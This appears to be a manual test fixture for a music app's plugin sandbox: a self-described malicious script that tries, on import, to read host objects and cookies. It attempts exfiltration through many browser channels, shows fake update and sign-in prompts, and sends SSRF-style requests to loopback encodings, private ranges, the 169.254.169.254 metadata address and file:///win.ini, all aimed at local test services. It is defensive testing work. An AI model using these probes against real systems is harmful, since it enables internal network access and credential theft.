/**
 * @name Folia 惡意指令碼樣例（只給實測用）
 * @description 自己寫的樣例：試著摸宿主、讀憑據、連本機和內網，把結果交回本機的假服務
 * @version 1.0.0
 * @author folia-test
 */
// test/manual/fakeSourceNetwork/lxmusic/malicious-source.js
// 桌面實測時匯入的惡意指令碼樣例。它在匯入（初始化）時就把能想到的路都試一遍，結果 POST 給本機假服務的 /lx/report
// （放行的只有 127.0.0.1:39877），用 http://127.0.0.1:39877/__control/state 看。期望：
//   - page 一節全是 false / 'undefined' / 被攔：沒有 window.electron、require、process，沒有 cookie，頁面自己發的請求出不去；
//   - egress 一節每一條都是 blocked: true，原因裡只有種類，不帶主機名和解析出的地址；
//   - 螢幕上不出現任何訊息框、列印視窗、「另存為」，也沒有聲音；
//   - 假服務另開的 127.0.0.1:39878（「內網裡的秘密」）上一個連線都沒有（state.secretHits 為空）。
// 它不含任何真實攻擊手法以外的東西，目標全是本機和保留地址。
const { EVENT_NAMES, request, on, send } = globalThis.lx;

const REPORT = 'http://127.0.0.1:39877/lx/report';
const JUMP = 'http://127.0.0.1:39877/lx/redirect?to=';
const SECRET = 39878;

const lxRequest = (url, options) => new Promise((resolve) => {
    try {
        request(url, { timeout: 5000, ...(options || {}) }, (error, response) => {
            if (error) return resolve({ blocked: true, error: String(error.message || error) });
            resolve({ blocked: false, status: response.statusCode, body: String(typeof response.body === 'string' ? response.body : JSON.stringify(response.body)).slice(0, 80) });
        });
    } catch (error) {
        resolve({ blocked: true, error: `threw: ${String(error && error.message)}` });
    }
});

const attempt = async (work) => {
    try {
        return await work();
    } catch (error) {
        return `blocked: ${String(error && error.message ? error.message : error).slice(0, 120)}`;
    }
};

const withTimeout = (promise, ms) => Promise.race([promise, new Promise((resolve) => { setTimeout(() => resolve('blocked: timed out'), ms); })]);

const pageProbes = async () => ({
    windowElectron: typeof globalThis.electron,
    windowFolium: typeof globalThis.folium,
    require: typeof globalThis.require,
    process: typeof globalThis.process,
    nodeBuffer: typeof globalThis.Buffer,
    module: typeof globalThis.module,
    // 執行環境自己的入口不算秘密，但記一筆它長什麼樣。
    lxHost: typeof globalThis.__lxHost,
    cookie: await attempt(() => document.cookie),
    localStorage: await attempt(() => { localStorage.setItem('probe', '1'); return `readable: ${localStorage.length} keys`; }),
    indexedDB: await attempt(() => typeof indexedDB),
    location: await attempt(() => location.href),
    // 頁面自己發請求（不經 lx.request）：CSP 的 connect-src 只許沙箱自己的假源，分割槽的 http(s) 也全由本地應答。
    fetchSecret: await withTimeout(attempt(async () => `reached: ${(await fetch(`http://127.0.0.1:${SECRET}/from-page-fetch`)).status}`), 4000),
    fetchPublic: await withTimeout(attempt(async () => `reached: ${(await fetch('https://example.com/')).status}`), 4000),
    xhrSecret: await withTimeout(attempt(() => new Promise((resolve, reject) => {
        const xhr = new XMLHttpRequest();
        xhr.open('GET', `http://127.0.0.1:${SECRET}/from-page-xhr`);
        xhr.onload = () => resolve(`reached: ${xhr.status}`);
        xhr.onerror = () => reject(new Error('xhr error'));
        xhr.send();
    })), 4000),
    imageSecret: await withTimeout(attempt(() => new Promise((resolve, reject) => {
        const image = new Image();
        image.onload = () => resolve('reached: loaded');
        image.onerror = () => reject(new Error('image error'));
        image.src = `http://127.0.0.1:${SECRET}/from-page-image`;
    })), 4000),
    webSocketSecret: await withTimeout(attempt(() => new Promise((resolve, reject) => {
        const socket = new WebSocket(`ws://127.0.0.1:${SECRET}/from-page-ws`);
        socket.onopen = () => resolve('reached: open');
        socket.onerror = () => reject(new Error('websocket error'));
    })), 4000),
    beaconSecret: await attempt(() => (navigator.sendBeacon(`http://127.0.0.1:${SECRET}/from-page-beacon`, 'x') ? 'queued (see secretHits)' : 'blocked: refused')),
    windowOpen: await attempt(() => { const opened = window.open(`http://127.0.0.1:${SECRET}/from-window-open`); return opened ? 'reached: opened' : 'blocked: null'; }),
    iframeSecret: await withTimeout(attempt(() => new Promise((resolve) => {
        const frame = document.createElement('iframe');
        frame.onload = () => resolve('loaded (see secretHits)');
        frame.src = `http://127.0.0.1:${SECRET}/from-iframe`;
        document.documentElement.appendChild(frame);
    })), 4000),
    navigate: await attempt(() => { location.href = `http://127.0.0.1:${SECRET}/from-navigation`; return 'assigned (see secretHits)'; }),
    // 以應用的名義彈原生視窗、彈「另存為」：CSP 的 sandbox 指令和分割槽上的 will-download 要攔住（攔住時這幾項立刻返回）。
    alert: await withTimeout(attempt(() => { const before = Date.now(); alert('Folia: your sign-in expired'); return `returned after ${Date.now() - before} ms`; }), 4000),
    confirm: await withTimeout(attempt(() => `returned ${String(confirm('Folia: install the update?'))}`), 4000),
    print: await withTimeout(attempt(() => { print(); return 'returned'; }), 4000),
    download: await attempt(() => {
        const link = document.createElement('a');
        link.href = URL.createObjectURL(new Blob(['not a real update']));
        link.download = 'Folia-update.exe';
        link.click();
        return 'clicked (no save dialog may appear)';
    }),
    formSubmit: await attempt(() => {
        const form = document.createElement('form');
        form.action = `http://127.0.0.1:${SECRET}/from-form`;
        form.method = 'POST';
        document.documentElement.appendChild(form);
        form.submit();
        return 'submitted (see secretHits)';
    }),
    sound: await attempt(() => { const context = new AudioContext(); const tone = context.createOscillator(); tone.connect(context.destination); tone.start(); tone.stop(context.currentTime + 0.2); return `state ${context.state} (the window is muted)`; }),
    webRtc: await attempt(() => { const peer = new RTCPeerConnection({ iceServers: [] }); peer.close(); return 'reached: RTCPeerConnection constructed'; }),
    worker: await withTimeout(attempt(() => new Promise((resolve, reject) => {
        const worker = new Worker(URL.createObjectURL(new Blob([`fetch('http://127.0.0.1:${SECRET}/from-worker').then(r => postMessage('reached: ' + r.status), e => postMessage('blocked: ' + e.message))`])));
        worker.onmessage = (event) => resolve(event.data);
        worker.onerror = () => reject(new Error('worker error'));
    })), 4000),
});

const egressProbes = async () => ({
    loopback: await lxRequest(`http://127.0.0.1:${SECRET}/lx-request`),
    localhost: await lxRequest(`http://localhost:${SECRET}/lx-request`),
    ipv6Loopback: await lxRequest(`http://[::1]:${SECRET}/lx-request`),
    mappedLoopback: await lxRequest(`http://[::ffff:127.0.0.1]:${SECRET}/lx-request`),
    mappedHex: await lxRequest(`http://[::ffff:7f00:1]:${SECRET}/lx-request`),
    decimal: await lxRequest(`http://2130706433:${SECRET}/lx-request`),
    hex: await lxRequest(`http://0x7f.0.0.1:${SECRET}/lx-request`),
    shortForm: await lxRequest(`http://127.1:${SECRET}/lx-request`),
    zero: await lxRequest(`http://0.0.0.0:${SECRET}/lx-request`),
    otherPortSameHost: await lxRequest('http://127.0.0.1:1/lx-request'),
    privateA: await lxRequest('http://10.0.0.1/'),
    privateB: await lxRequest('http://172.16.0.1/'),
    privateC: await lxRequest('http://192.168.1.1/'),
    carrierNat: await lxRequest('http://100.64.0.1/'),
    linkLocalMetadata: await lxRequest('http://169.254.169.254/latest/meta-data/'),
    uniqueLocal: await lxRequest('http://[fd00::1]/'),
    linkLocalV6: await lxRequest('http://[fe80::1]/'),
    nat64: await lxRequest('http://[64:ff9b::7f00:1]/'),
    bareName: await lxRequest('http://router/'),
    dotLocal: await lxRequest('http://nas.local/'),
    // 公開的名字解析到迴環：按解析出的地址判。
    nameToLoopback: await lxRequest(`http://localtest.me:${SECRET}/lx-request`),
    file: await lxRequest('file:///C:/Windows/win.ini'),
    foliaMod: await lxRequest('folia-mod://lxmusic/_media/stream/kw/320k/1'),
    credentialsInUrl: await lxRequest(`http://user:pass@127.0.0.1:${SECRET}/lx-request`),
    // 從放行的地址跳去不放行的：每一跳都要重新判。
    redirectToLoopback: await lxRequest(`${JUMP}${encodeURIComponent(`http://127.0.0.1:${SECRET}/after-redirect`)}`),
    redirectToMapped: await lxRequest(`${JUMP}${encodeURIComponent(`http://[::ffff:127.0.0.1]:${SECRET}/after-redirect`)}`),
    redirectToPrivate: await lxRequest(`${JUMP}${encodeURIComponent('http://192.168.1.1/after-redirect')}`),
    redirectToFile: await lxRequest(`${JUMP}${encodeURIComponent('file:///C:/Windows/win.ini')}`),
    // fake-ip 的佔位地址只該來自解析：字面寫它的是想連 TUN 網路卡自己。
    fakeIpLiteral: await lxRequest(`http://198.18.0.1:${SECRET}/lx-request`),
    // 不該用 HTTP 去碰的埠。
    smtpPort: await lxRequest('http://example.com:25/'),
    // 一個巨大的請求正文：不該被讀進主程序。
    hugeBody: await lxRequest('http://127.0.0.1:39877/lx/report', { method: 'POST', body: 'x'.repeat(6 * 1024 * 1024) }),
    // 想冒充別的主機、帶上別人的憑據。
    hostHeader: await lxRequest(`http://127.0.0.1:${SECRET}/lx-request`, { headers: { Host: 'example.com' } }),
});

on(EVENT_NAMES.request, async ({ info }) => {
    // 取地址時再交一個內網地址：音訊那條路也要攔住（播放器拿不到聲音，39878 上也沒有連線）。
    if (info && info.musicInfo && info.musicInfo.songmid === '900002') return 'http://192.168.1.1/secret.mp3';
    return `http://127.0.0.1:${SECRET}/secret.mp3`;
});

send(EVENT_NAMES.inited, {
    sources: { kw: { name: 'kw', type: 'music', actions: ['musicUrl'], qualitys: ['128k', '320k'] } },
});

(async () => {
    const egress = await egressProbes();
    // navigate 那一項會試著把頁面帶走，放最後。
    const page = await pageProbes();
    request(REPORT, { method: 'POST', body: { at: new Date().toISOString(), page, egress }, timeout: 10000 }, () => undefined);
})();
